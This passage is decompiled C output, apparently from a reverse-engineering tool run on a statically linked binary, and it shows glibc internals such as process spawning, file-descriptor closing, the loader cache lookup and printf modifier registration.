            if (iVar6 == 0) {
              __close_nocancel(local_d0[(int)__fd]);
              puVar5 = local_d0 + (int)local_114;
              if (!bVar3) {
                fcntl(*puVar5,2,0);
              }
              param_1[0x1c] = *puVar5;
              puVar5 = param_1;
              *(uint **)(param_1 + 0x3a) = proc_file_chain;
              proc_file_chain = puVar5;
            }
LAB_0042c40f:
            iVar4 = proc_file_chain_lock;
            if (__libc_single_threaded == '\0') {
              if (DAT_004b4654 != 0) goto LAB_0042c4d8;
              DAT_004b4658 = 0;
              LOCK();
              proc_file_chain_lock = DAT_004b4654;
              UNLOCK();
              if (1 < iVar4) {
                __lll_lock_wake_private(&proc_file_chain_lock);
              }
            }
            else if (DAT_004b4654 == 0) {
              DAT_004b4658 = 0;
              proc_file_chain_lock = 0;
            }
            else {
LAB_0042c4d8:
              DAT_004b4654 = DAT_004b4654 + -1;
            }
            __libc_cleanup_pop_restore(&local_f8);
            posix_spawn_file_actions_destroy(&local_98);
            if (iVar6 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | local_118;
              goto LAB_0042c201;
            }
            *(int *)(in_FS_OFFSET + -0x10) = iVar6;
          }
        }
        __close_nocancel(local_d0[(int)__fd]);
        __close_nocancel(local_d0[(int)local_114]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_0042c201:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return param_1;
  }
  __stack_chk_fail();
}

// ---- _Fork @ 0043b460 ----
undefined8 _Fork(void)

{
  long in_FS_OFFSET;
  undefined1 auStack_28 [8];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  __abort_lock_rdlock(auStack_28);
  syscall();
  __abort_lock_unlock(auStack_28);
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return 0x38;
}

// ---- __closefrom_fallback @ 0043d220 ----

undefined4 __closefrom_fallback(int param_1,char param_2)

{
  byte bVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  __off64_t _Var6;
  uint uVar7;
  undefined1 *puVar8;
  char *pcVar9;
  undefined4 uVar10;
  undefined1 *puVar11;
  long in_FS_OFFSET;
  undefined1 auStack_438 [16];
  ushort local_428;
  byte local_425;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = __open64_nocancel("/proc/self/fd/",0x10000,0);
  if (iVar3 == -1) {
    if ((*(int *)(in_FS_OFFSET + -0x10) - 0x17U < 2 || *(int *)(in_FS_OFFSET + -0x10) == 0xc) &&
       (param_2 != '\0')) {
      iVar3 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar4 = __close_nocancel(iVar3), iVar4 != 0) {
          if (((iVar4 == -1) && (*(int *)(in_FS_OFFSET + -0x10) != 9)) ||
             (iVar3 = iVar3 + 1, iVar3 == 0x7fffffff)) break;
        }
      }
      iVar3 = __open64_nocancel("/proc/self/fd/",0x10000,0);
      if (iVar3 != -1) goto LAB_0043d270;
    }
    uVar10 = 0;
  }
  else {
LAB_0043d270:
    do {
      lVar5 = getdents64(iVar3,auStack_438,0x400);
      if (lVar5 == -1) break;
      if (lVar5 == 0) {
        uVar10 = 1;
        goto LAB_0043d34b;
      }
      bVar2 = false;
      puVar11 = auStack_438 + local_428;
      puVar8 = auStack_438;
      bVar1 = local_425;
      if (local_425 == 0x2e) goto LAB_0043d327;
      while( true ) {
        uVar7 = (uint)bVar1;
        if ((int)(char)bVar1 - 0x30U < 10) {
          pcVar9 = puVar8 + 0x13;
          iVar4 = 0;
          do {
            pcVar9 = pcVar9 + 1;
            iVar4 = (int)(char)((char)uVar7 + -0x30) + iVar4 * 10;
            uVar7 = (uint)*pcVar9;
          } while (uVar7 - 0x30 < 10);
        }
        else {
          iVar4 = 0;
        }
        if (iVar3 == iVar4) goto LAB_0043d327;
        if (iVar4 < param_1) goto LAB_0043d327;
        __close_nocancel();
        if (auStack_438 + lVar5 == puVar11) break;
        bVar2 = true;
        puVar8 = puVar11;
        while( true ) {
          puVar11 = puVar8 + *(ushort *)(puVar8 + 0x10);
          bVar1 = puVar8[0x13];
          if (puVar8[0x13] != 0x2e) break;
LAB_0043d327:
          puVar8 = puVar11;
          if (auStack_438 + lVar5 == puVar11) {
            if (!bVar2) goto LAB_0043d270;
            goto LAB_0043d335;
          }
        }
      }
LAB_0043d335:
      _Var6 = lseek64(iVar3,0,0);
    } while (-1 < _Var6);
    uVar10 = 0;
LAB_0043d34b:
    __close_nocancel(iVar3);
  }
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return uVar10;
}

// ---- __readonly_area @ 0043d410 ----

undefined8 __readonly_area(ulong param_1,long param_2)

{
  char *pcVar1;
  char *pcVar2;
  ulong uVar3;
  char cVar4;
  uint uVar5;
  FILE *__stream;
  __ssize_t _Var6;
  ulong uVar7;
  ulong uVar8;
  undefined8 uVar9;
  long in_FS_OFFSET;
  char *local_60;
  size_t local_58;
  char *local_50;
  char *local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  __stream = fopen64("/proc/self/maps","rce");
  if (__stream == (FILE *)0x0) {
    if ((*(uint *)(in_FS_OFFSET + -0x10) < 0x19) &&
       ((0x1002004UL >> ((ulong)*(uint *)(in_FS_OFFSET + -0x10) & 0x3f) & 1) != 0))
    goto LAB_0043d5fa;
  }
  else {
    uVar5 = __stream->_flags;
    __stream->_flags = uVar5 | 0x8000;
    local_60 = (char *)0x0;
    local_58 = 0;
    pcVar2 = local_48;
    if ((uVar5 & 0x10) == 0) {
      uVar3 = param_1 + param_2;
      while( true ) {
        _Var6 = getdelim(&local_60,&local_58,10,__stream);
        pcVar2 = local_48;
        if (_Var6 < 1) break;
        uVar7 = __isoc23_strtoumax(local_60,&local_50,0x10);
        pcVar2 = local_48;
        if (local_50 == local_60) break;
        pcVar1 = local_50 + 1;
        cVar4 = *local_50;
        local_50 = pcVar1;
        if (cVar4 != '-') break;
        uVar8 = __isoc23_strtoumax(pcVar1,&local_48,0x10);
        pcVar2 = local_48;
        if ((local_48 == local_50) || (pcVar2 = local_48 + 1, *local_48 != ' ')) break;
        if ((uVar7 < uVar3) && (param_1 < uVar8)) {
          pcVar2 = local_48 + 2;
          if ((local_48[1] == 'r') && (pcVar2 = local_48 + 3, local_48[2] == '-')) {
            if (param_1 < uVar7) {
LAB_0043d576:
              if (uVar8 < uVar3) {
                param_2 = (param_2 + uVar7) - uVar8;
              }
              else {
                param_2 = (param_2 - uVar3) + uVar7;
              }
LAB_0043d4b0:
              if (param_2 != 0) goto LAB_0043d4b9;
            }
            else if (uVar8 < uVar3) {
              if (param_1 < uVar7) goto LAB_0043d576;
              param_2 = (param_2 + param_1) - uVar8;
              goto LAB_0043d4b0;
            }
            local_48 = pcVar2;
            fclose(__stream);
            free(local_60);
            goto LAB_0043d5fa;
          }
          break;
        }
LAB_0043d4b9:
        local_48 = pcVar2;
        pcVar2 = local_48;
        if ((__stream->_flags & 0x10) != 0) break;
      }
    }
    local_48 = pcVar2;
    fclose(__stream);
    free(local_60);
    if (param_2 == 0) {
LAB_0043d5fa:
      uVar9 = 1;
      goto LAB_0043d5ac;
    }
  }
  uVar9 = 0xffffffff;
LAB_0043d5ac:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar9;
  }
  __stack_chk_fail();
}

// ---- expand_dynamic_string_token @ 0043ed70 ----

char * expand_dynamic_string_token(long param_1,char *param_2)

{
  long lVar1;
  char *pcVar2;
  size_t sVar3;
  ulong uVar4;
  void *pvVar5;
  ulong uVar6;
  
  lVar1 = _dl_dst_count(param_2);
  if (lVar1 == 0) {
    pcVar2 = strdup(param_2);
    return pcVar2;
  }
  sVar3 = strlen(param_2);
  pcVar2 = *(char **)(param_1 + 0x388);
  if (pcVar2 == (char *)0x0) {
    if (**(char **)(param_1 + 8) != '\0') {
      __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x170,
                         "expand_dynamic_string_token");
    }
    pcVar2 = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x388) = pcVar2;
    if ((char *)0xfffffffffffffffd < pcVar2 + -1) goto LAB_0043ee34;
  }
  else if (pcVar2 == (char *)0xffffffffffffffff) {
LAB_0043ee34:
    uVar4 = 0;
    goto LAB_0043edc6;
  }
  uVar4 = strlen(pcVar2);
LAB_0043edc6:
  uVar6 = _dl_platformlen;
  if (_dl_platformlen < 0x14) {
    uVar6 = 0x14;
  }
  if (uVar6 < uVar4) {
    uVar6 = uVar4;
  }
  pvVar5 = malloc(sVar3 + 1 + (uVar6 - 4) * lVar1);
  if (pvVar5 != (void *)0x0) {
    pcVar2 = (char *)_dl_dst_substitute(param_1,param_2,pvVar5);
    return pcVar2;
  }
  return (char *)0x0;
}

// ---- _dl_load_cache_lookup @ 004470b0 ----

char * _dl_load_cache_lookup(undefined8 param_1)

{
  long *plVar1;
  long lVar2;
  char *pcVar3;
  size_t sVar4;
  long *__addr;
  ulong uVar5;
  undefined8 auStack_30 [2];
  undefined8 local_20 [2];
  
  if (((byte)_dl_debug_mask & 1) != 0) {
    auStack_30[0] = 0x447239;
    local_20[0] = param_1;
    _dl_debug_printf(" search cache=%s\n","/etc/ld.so.cache");
    param_1 = local_20[0];
  }
  if (cache == (long *)0x0) {
    auStack_30[0] = 0x44717c;
    local_20[0] = param_1;
    __addr = (long *)_dl_sysdep_read_whole_file("/etc/ld.so.cache",&cachesize,1);
    if (__addr != (long *)0xffffffffffffffff) {
      if (0x30 < cachesize) {
        if (((*__addr != 0x646c2d6362696c67 || __addr[1] != 0x686361632e6f732e) ||
            ((int)__addr[2] != 0x312e3165)) ||
           (cachesize / 0x18 - 2 < (ulong)*(uint *)((long)__addr + 0x14))) goto LAB_004471be;
        plVar1 = __addr;
        if ((*(byte *)((long)__addr + 0x1c) != 0) && ((*(byte *)((long)__addr + 0x1c) & 3) != 2)) {
          auStack_30[0] = 0x447352;
          munmap(__addr,cachesize);
          cache_new = (long *)0xffffffffffffffff;
          cache = (long *)0xffffffffffffffff;
          return (char *)0x0;
        }
        goto LAB_004470ea;
      }
      if (0x10 < cachesize) {
LAB_004471be:
        if (((*__addr == 0x2e312d6f732e646c) && (*(int *)((long)__addr + 7) == 0x302e372e)) &&
           ((ulong)*(uint *)((long)__addr + 0xc) <= (cachesize - 0x10) / 0xc)) {
          uVar5 = (ulong)*(uint *)((long)__addr + 0xc) * 0xc + 0x17 & 0xfffffffffffffff8;
          plVar1 = (long *)((long)__addr + uVar5);
          if (((cachesize < uVar5 + 0x30) ||
              (*plVar1 != 0x646c2d6362696c67 || plVar1[1] != 0x686361632e6f732e)) ||
             ((int)plVar1[2] != 0x312e3165)) {
            cache_new = (long *)0xffffffffffffffff;
            plVar1 = cache_new;
          }
          else if ((*(byte *)((long)plVar1 + 0x1c) != 0) &&
                  ((*(byte *)((long)plVar1 + 0x1c) & 3) != 2)) {
            cache = (long *)0xffffffffffffffff;
            cache_new = (long *)0xffffffffffffffff;
            auStack_30[0] = 0x4473c6;
            munmap(__addr,cachesize);
            if (cache == (long *)0x0) {
              auStack_30[0] = 0x4473f9;
              __libc_assert_fail("cache != NULL","dl-cache.c",0x1ca,"_dl_load_cache_lookup");
            }
            goto LAB_004470d9;
          }
          goto LAB_004470ea;
        }
      }
      auStack_30[0] = 0x4471d6;
      munmap(__addr,cachesize);
    }
    cache = (long *)0xffffffffffffffff;
  }
  else {
LAB_004470d9:
    plVar1 = cache_new;
    __addr = cache;
    if (cache == (long *)0xffffffffffffffff) {
      return (char *)0x0;
    }
LAB_004470ea:
    cache = __addr;
    cache_new = plVar1;
    if (cache_new == (long *)0xffffffffffffffff) {
      lVar2 = (ulong)*(uint *)((long)cache + 0xc) * 0xc + 0x10;
      auStack_30[0] = 0x447216;
      pcVar3 = (char *)search_cache((long)cache + lVar2,(int)cachesize - (int)lVar2,cache + 2,
                                    (ulong)*(uint *)((long)cache + 0xc),0xc);
    }
    else {
      auStack_30[0] = 0x447110;
      pcVar3 = (char *)search_cache(cache_new,cachesize,cache_new + 6,
                                    *(undefined4 *)((long)cache_new + 0x14),0x18);
    }
    if (((byte)_dl_debug_mask & 1) == 0) {
      if (pcVar3 != (char *)0x0) {
LAB_00447129:
        auStack_30[0] = 0x447131;
        sVar4 = strlen(pcVar3);
        lVar2 = -(sVar4 + 0x18 & 0xfffffffffffffff0);
        *(undefined8 *)((long)auStack_30 + lVar2) = 0x447151;
        pcVar3 = (char *)memcpy((void *)((long)local_20 + lVar2),pcVar3,sVar4 + 1);
        *(undefined8 *)((long)auStack_30 + lVar2) = 0x447159;
        pcVar3 = strdup(pcVar3);
        return pcVar3;
      }
    }
    else if (pcVar3 != (char *)0x0) {
      auStack_30[0] = 0x44725e;
      _dl_debug_printf("  trying file=%s\n",pcVar3);
      goto LAB_00447129;
    }
  }
  return (char *)0x0;
}

// ---- register_printf_modifier @ 0045b5e0 ----

undefined4 register_printf_modifier(uint *param_1)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  undefined8 *puVar4;
  byte bVar5;
  uint *puVar6;
  long lVar7;
  long in_FS_OFFSET;
  bool bVar8;
  
  uVar2 = *param_1;
  puVar6 = param_1;
  if (uVar2 == 0) {
LAB_0045b612:
    uVar3 = 0x16;
LAB_0045b617:
    *(undefined4 *)(in_FS_OFFSET + -0x10) = uVar3;
    return 0xffffffff;
  }
  do {
    if (0xff < uVar2) goto LAB_0045b612;
    uVar2 = puVar6[1];
    puVar6 = puVar6 + 1;
  } while (uVar2 != 0);
  if (next_bit - 0x10U < 8) {
    uVar3 = 0x1c;
    goto LAB_0045b617;
  }
  LOCK();
  bVar8 = lock == 0;
  if (bVar8) {
    lock = 1;
  }
  UNLOCK();
  if (!bVar8) {
    __lll_lock_wait_private(&lock);
  }
  if ((__printf_modifier_table != (void *)0x0) ||
     (__printf_modifier_table = calloc(0xff,8), __printf_modifier_table != (void *)0x0)) {
    lVar7 = (long)puVar6 - (long)param_1;
    puVar4 = (undefined8 *)malloc(lVar7 + 0x10);
    if (puVar4 != (undefined8 *)0x0) {
      *puVar4 = *(undefined8 *)((long)__printf_modifier_table + (ulong)(byte)*param_1 * 8);
      bVar5 = (byte)next_bit;
      next_bit = next_bit + 1;
      *(int *)(puVar4 + 1) = 1 << (bVar5 & 0x1f);
      wmemcpy((wchar_t *)((long)puVar4 + 0xc),(wchar_t *)(param_1 + 1),lVar7 >> 2);
      *(undefined8 **)((long)__printf_modifier_table + (ulong)(byte)*param_1 * 8) = puVar4;
      uVar3 = *(undefined4 *)(puVar4 + 1);
      goto LAB_0045b6d2;
    }
  }
  uVar3 = 0xffffffff;
LAB_0045b6d2:
  iVar1 = lock;
  LOCK();
  lock = 0;
  UNLOCK();
  if (1 < iVar1) {
    __lll_lock_wake_private(&lock);
  }
  return uVar3;
}

// ---- __handle_registered_modifier_mb @ 0045b750 ----

bool __handle_registered_modifier_mb(undefined8 *param_1,long param_2)

{
  byte *pbVar1;
  byte bVar2;
  byte bVar3;
  byte *pbVar4;
  uint *puVar5;
  int iVar6;
  byte *pbVar7;
  int iVar8;
  uint *puVar9;
  long *plVar10;
  byte *pbVar11;
  byte *pbVar12;
  
  pbVar4 = (byte *)*param_1;
  plVar10 = *(long **)(__printf_modifier_table + (ulong)*pbVar4 * 8);
  if (plVar10 == (long *)0x0) {
    return true;
  }
  bVar2 = pbVar4[1];
  pbVar1 = pbVar4 + 1;
  pbVar11 = (byte *)0x0;
  iVar6 = 0;
  iVar8 = 0;
  while (pbVar7 = pbVar1, puVar5 = (uint *)((long)plVar10 + 0xc), bVar3 = bVar2, pbVar12 = pbVar11,
        bVar2 == 0) {
    while (*(int *)((long)plVar10 + 0xc) != 0) {
      plVar10 = (long *)*plVar10;
      if (plVar10 == (long *)0x0) goto LAB_0045b830;
    }
LAB_0045b807:
    if ((long)iVar6 < (long)pbVar7 - (long)pbVar4) {
      iVar8 = (int)plVar10[1];
      iVar6 = (int)((long)pbVar7 - (long)pbVar4);
      pbVar11 = pbVar7;
    }
    plVar10 = (long *)*plVar10;
    if (plVar10 == (long *)0x0) {
LAB_0045b830:
      if (iVar8 != 0) {
        *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)iVar8;
        *param_1 = pbVar11;
      }
      return iVar8 == 0;
    }
  }
LAB_0045b7b7:
  while( true ) {
    puVar9 = puVar5;
    pbVar11 = pbVar7;
    if (*puVar9 != 0) break;
    if ((long)pbVar11 - (long)pbVar4 <= (long)iVar6) goto LAB_0045b7f0;
    iVar8 = (int)plVar10[1];
    plVar10 = (long *)*plVar10;
    iVar6 = (int)((long)pbVar11 - (long)pbVar4);
    if (plVar10 == (long *)0x0) goto LAB_0045b830;
    pbVar7 = pbVar1;
    puVar5 = (uint *)((long)plVar10 + 0xc);
    bVar3 = bVar2;
    pbVar12 = pbVar11;
  }
  if ((uint)bVar3 == *puVar9) {
    bVar3 = pbVar11[1];
    pbVar7 = pbVar11 + 1;
    puVar5 = puVar9 + 1;
    if (bVar3 != 0) goto LAB_0045b7b7;
    pbVar11 = pbVar12;
    if (puVar9[1] == 0) goto LAB_0045b807;
  }
LAB_0045b7f0:
  plVar10 = (long *)*plVar10;
  pbVar11 = pbVar12;
  if (plVar10 == (long *)0x0) goto LAB_0045b830;
  pbVar7 = pbVar1;
  puVar5 = (uint *)((long)plVar10 + 0xc);
  bVar3 = bVar2;
  goto LAB_0045b7b7;
}

// ---- __handle_registered_modifier_wc @ 0045b870 ----

bool __handle_registered_modifier_wc(undefined8 *param_1,long param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  ulong uVar5;
  int iVar6;
  uint uVar7;
  long *plVar8;
  ulong uVar9;
  uint *puVar10;
  
  puVar1 = (uint *)*param_1;
  plVar8 = *(long **)(__printf_modifier_table + (ulong)*puVar1 * 8);
  if (plVar8 == (long *)0x0) {
    return true;
  }
  puVar10 = (uint *)0x0;
  uVar9 = 0;
  iVar6 = 0;
  while (puVar1[1] == 0) {
    while (puVar3 = puVar1 + 1, *(int *)((long)plVar8 + 0xc) != 0) {
      plVar8 = (long *)*plVar8;
      if (plVar8 == (long *)0x0) goto LAB_0045b8ff;
    }
LAB_0045b937:
    uVar5 = (long)puVar3 - (long)puVar1 >> 2;
    if ((long)(int)uVar9 < (long)uVar5) {
LAB_0045b8ee:
      iVar6 = (int)plVar8[1];
      uVar9 = uVar5 & 0xffffffff;
      puVar10 = puVar3;
    }
    plVar8 = (long *)*plVar8;
    if (plVar8 == (long *)0x0) goto LAB_0045b8ff;
  }
  do {
    puVar3 = puVar1 + 1;
    puVar2 = (uint *)((long)plVar8 + 0xc);
    uVar7 = puVar1[1];
    do {
      puVar4 = puVar2;
      if (*puVar4 == 0) {
        uVar5 = (long)puVar3 - (long)puVar1 >> 2;
        if ((long)uVar5 <= (long)(int)uVar9) goto LAB_0045b920;
        goto LAB_0045b8ee;
      }
      if (*puVar4 != uVar7) goto LAB_0045b920;
      uVar7 = puVar3[1];
      puVar3 = puVar3 + 1;
      puVar2 = puVar4 + 1;
    } while (uVar7 != 0);
    if (puVar4[1] == 0) goto LAB_0045b937;
LAB_0045b920:
    plVar8 = (long *)*plVar8;
  } while (plVar8 != (long *)0x0);
LAB_0045b8ff:
  if (iVar6 != 0) {
    *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)iVar6;
    *param_1 = puVar10;
  }
  return iVar6 == 0;
}

// ---- _IO_switch_to_main_wget_area @ 0045c760 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined8 *puVar1;
  undefined8 uVar2;
  
  puVar1 = *(undefined8 **)(param_1 + 0x28);
  *param_1 = *param_1 & 0xfffffeff;
  uVar2 = puVar1[10];
  puVar1[10] = puVar1[1];
  puVar1[1] = uVar2;
  uVar2 = puVar1[2];
  *puVar1 = puVar1[8];
  puVar1[2] = puVar1[8];
  puVar1[8] = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 0045ce20 ----

undefined8 _IO_switch_to_wget_mode(uint *param_1)

{
  uint uVar1;
  undefined8 uVar2;
  ulong *puVar3;
  ulong uVar4;
  
  puVar3 = *(ulong **)(param_1 + 0x28);
  uVar4 = puVar3[4];
  if (puVar3[3] < uVar4) {
    uVar2 = (**(code **)(puVar3[0x1c] + 0x18))(param_1,0xffffffff);
    if ((int)uVar2 == -1) {
      return uVar2;
    }
    puVar3 = *(ulong **)(param_1 + 0x28);
    uVar4 = puVar3[4];
  }
  uVar1 = *param_1;
  if ((uVar1 & 0x100) == 0) {
    puVar3[2] = puVar3[6];
    if (puVar3[1] < uVar4) {
      puVar3[1] = uVar4;
    }
  }
  else {
    puVar3[2] = puVar3[9];
  }
  *puVar3 = uVar4;
  puVar3[5] = uVar4;
  puVar3[3] = uVar4;
  *param_1 = uVar1 & 0xfffff7ff;
  return 0;
}

// ---- execve @ 00467620 ----
int execve(char *__path,char **__argv,char **__envp)

{
  syscall();
  return 0x3b;
}

// ---- maybe_script_execute @ 00467660 ----

void maybe_script_execute(undefined8 param_1,long *param_2,char **param_3)

{
  long lVar1;
  undefined8 *puVar2;
  ulong uVar3;
  long lVar4;
  long lVar5;
  undefined1 *puVar6;
  char **__argv;
  long in_FS_OFFSET;
  undefined *puStack_50;
  undefined8 local_48;
  undefined8 local_40;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  lVar4 = 0;
  if (*param_2 == 0) {
    __argv = (char **)&local_48;
    local_48 = "/bin/sh";
    puVar2 = &local_48;
    local_40 = param_1;
LAB_004676fb:
    puVar6 = (undefined1 *)puVar2;
    __argv[2] = (char *)0x0;
LAB_00467704:
    *(undefined8 *)(puVar6 + -8) = 0x467712;
    execve("/bin/sh",__argv,param_3);
  }
  else {
    do {
      lVar5 = lVar4 + 1;
      if (param_2[lVar5] == 0) {
        lVar1 = -(lVar4 * 8 + 0x27U & 0xfffffffffffffff0);
        puVar6 = (undefined1 *)((long)&local_48 + lVar1);
        uVar3 = (long)&local_48 + lVar1 + 7;
        __argv = (char **)(uVar3 & 0xfffffffffffffff8);
        uVar3 = uVar3 >> 3;
        *(undefined **)(uVar3 * 8) = &DAT_0047fa24;
        *(undefined8 *)(uVar3 * 8 + 8) = param_1;
        puVar2 = (undefined8 *)((long)&local_48 + lVar1);
        if (lVar5 == 1) goto LAB_004676fb;
        *(undefined8 *)((long)&puStack_50 + lVar1) = 0x46774e;
        __memcpy_chk(__argv + 2,param_2 + 1,lVar5 * 8,lVar4 * 8 + 8);
        goto LAB_00467704;
      }
      lVar4 = lVar5;
    } while (lVar5 != 0x7ffffffe);
    *(undefined4 *)(in_FS_OFFSET + -0x10) = 7;
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  puStack_50 = &UNK_0046777d;
  __stack_chk_fail();
}

// ---- _dl_close_worker @ 0046ef10 ----
void _dl_close_worker(long param_1,char param_2)

{
  uint *puVar1;
  undefined **ppuVar2;
  size_t __size;
  long *plVar3;
  void *pvVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  long lVar7;
  byte bVar8;
  char cVar9;
  int iVar10;
  uint uVar11;
  pthread_mutex_t *ppVar12;
  undefined *puVar13;
  uint *puVar14;
  undefined *puVar15;
  undefined **ppuVar16;
  pthread_mutex_t *ppVar17;
  undefined4 *puVar18;
  uint uVar19;
  undefined *puVar20;
  pthread_mutex_t *ppVar21;
  long lVar22;
  undefined4 *puVar23;
  pthread_mutex_t *ppVar24;
  undefined1 *puVar25;
  pthread_mutex_t *ppVar26;
  ulong uVar27;
  long lVar28;
  uint uVar29;
  undefined4 uVar30;
  pthread_mutex_t *ppVar31;
  ulong uVar32;
  void *pvVar33;
  undefined1 auStack_b8 [8];
  pthread_mutex_t *local_b0;
  pthread_mutex_t *local_a8;
  pthread_mutex_t *local_a0;
  uint local_98;
  uint local_94;
  long local_90;
  long local_88;
  undefined1 *local_80;
  pthread_mutex_t *local_78;
  uint local_70;
  byte local_6a;
  char local_69;
  pthread_mutex_t *local_68;
  ulong local_60;
  pthread_mutex_t *local_58;
  pthread_mutex_t *local_50;
  pthread_mutex_t *local_48;
  pthread_mutex_t *local_40;
  
  iVar10 = *(int *)(param_1 + 0x350) + -1;
  *(int *)(param_1 + 0x350) = iVar10;
  local_69 = param_2;
  if ((*(ulong *)(param_1 + 0x350) & 0x3ffffffff) == 0x200000000) {
    if (dl_close_state_2 == 0) {
      ppVar17 = *(pthread_mutex_t **)(param_1 + 0x30);
      local_90 = (long)ppVar17 * 4;
      local_88 = (long)ppVar17 * 0xa0;
      puVar25 = auStack_b8;
      do {
        dl_close_state_2 = 1;
        uVar29 = *(uint *)(&DAT_004adc88 + local_88);
        lVar7 = -((long)(ulong)uVar29 * 8 + 0xfU & 0xfffffffffffffff0);
        ppVar12 = (pthread_mutex_t *)((ulong)(puVar25 + lVar7 + 7) & 0xfffffffffffffff8);
        puVar13 = *(undefined **)((long)&_dl_ns + local_88);
        uVar27 = (ulong)(puVar25 + lVar7 + 7) >> 3;
        local_80 = puVar25;
        if (puVar13 == (undefined *)0x0) {
          if (uVar29 != 0) goto LAB_0046fccd;
          local_40 = ppVar17;
          if (param_1 == 0) {
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fc67;
            _dl_sort_maps(ppVar12,0,0,1);
            ppVar17 = local_40;
          }
          else {
            iVar10 = *(int *)(param_1 + 0x424);
            puVar13 = *(undefined **)(uVar27 * 8);
            *(undefined **)((long)ppVar12 + (long)iVar10 * 8) = puVar13;
            *(int *)(puVar13 + 0x424) = iVar10;
            *(long *)(uVar27 * 8) = param_1;
            *(undefined4 *)(param_1 + 0x424) = 0;
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fb72;
            _dl_sort_maps(ppVar12,0,1,1);
            ppVar17 = local_40;
          }
        }
        else {
          uVar19 = 0;
          ppVar26 = ppVar12;
          do {
            *(uint *)(puVar13 + 0x424) = uVar19;
            uVar19 = uVar19 + 1;
            puVar13[0x355] = puVar13[0x355] & 0xf3;
            ppVar26->__align = (long)puVar13;
            puVar13 = *(undefined **)(puVar13 + 0x18);
            ppVar26 = (pthread_mutex_t *)&(ppVar26->__data).__owner;
          } while (puVar13 != (undefined *)0x0);
          if (uVar29 != uVar19) {
LAB_0046fccd:
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fcec;
            __libc_assert_fail("idx == nloaded","dl-close.c",0x9a,"_dl_close_worker");
          }
          if (param_1 != 0) {
            iVar10 = *(int *)(param_1 + 0x424);
            puVar13 = *(undefined **)(uVar27 * 8);
            *(undefined **)((long)ppVar12 + (long)iVar10 * 8) = puVar13;
            *(int *)(puVar13 + 0x424) = iVar10;
            *(long *)(uVar27 * 8) = param_1;
            *(undefined4 *)(param_1 + 0x424) = 0;
          }
          uVar19 = 0;
LAB_0046f094:
          do {
            puVar13 = *(undefined **)((long)ppVar12 + (long)(int)uVar19 * 8);
            if ((puVar13[0x355] & 8) == 0) {
              if (((((*(ulong *)(puVar13 + 0x350) & 0x3ffffffff) == 0x200000000) &&
                   (puVar13[0x357] == '\0')) && (*(long *)(puVar13 + 0x498) == 0)) &&
                 ((puVar13[0x355] & 4) == 0)) {
                uVar19 = uVar19 + 1;
                if (uVar29 <= uVar19) break;
                goto LAB_0046f094;
              }
              plVar3 = *(long **)(puVar13 + 0x400);
              puVar13[0x355] = puVar13[0x355] | 0xc;
              *(undefined4 *)(puVar13 + 0x424) = 0xffffffff;
              if (plVar3 != (long *)0x0) {
                lVar28 = plVar3[1];
                while (lVar28 != 0) {
                  uVar11 = *(uint *)(lVar28 + 0x424);
                  if (uVar11 != 0xffffffff) {
                    if (((int)uVar11 < 0) || (uVar29 <= uVar11)) {
                      *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f154;
                      __libc_assert_fail("(*lp)->l_idx >= 0 && (*lp)->l_idx < nloaded","dl-close.c",
                                         0xca,"_dl_close_worker");
                    }
                    if ((*(byte *)(lVar28 + 0x355) & 4) == 0) {
                      *(byte *)(lVar28 + 0x355) = *(byte *)(lVar28 + 0x355) | 4;
                      iVar10 = *(int *)(plVar3[1] + 0x424);
                      if (iVar10 <= (int)uVar19) {
                        uVar19 = iVar10 - 1;
                      }
                    }
                  }
                  lVar28 = plVar3[2];
                  plVar3 = plVar3 + 1;
                }
              }
              puVar14 = *(uint **)(puVar13 + 0x408);
              if ((puVar14 != (uint *)0x0) && (*puVar14 != 0)) {
                puVar1 = puVar14 + (ulong)*puVar14 * 2;
                do {
                  lVar28 = *(long *)(puVar14 + 2);
                  uVar11 = *(uint *)(lVar28 + 0x424);
                  if (uVar11 != 0xffffffff) {
                    if (((int)uVar11 < 0) || (uVar29 <= uVar11)) {
                      *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f1f1;
                      __libc_assert_fail("jmap->l_idx >= 0 && jmap->l_idx < nloaded","dl-close.c",
                                         0xe3,"_dl_close_worker");
                    }
                    if ((*(byte *)(lVar28 + 0x355) & 4) == 0) {
                      *(byte *)(lVar28 + 0x355) = *(byte *)(lVar28 + 0x355) | 4;
                      if ((int)uVar11 <= (int)uVar19) {
                        uVar19 = uVar11 - 1;
                      }
                    }
                  }
                  puVar14 = puVar14 + 2;
                } while (puVar1 != puVar14);
              }
            }
            uVar19 = uVar19 + 1;
          } while (uVar19 < uVar29);
          local_58 = (pthread_mutex_t *)(ulong)uVar29;
          local_50 = ppVar17;
          *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f24f;
          _dl_sort_maps(ppVar12,uVar29,param_1 != 0,1);
          ppVar17 = local_50;
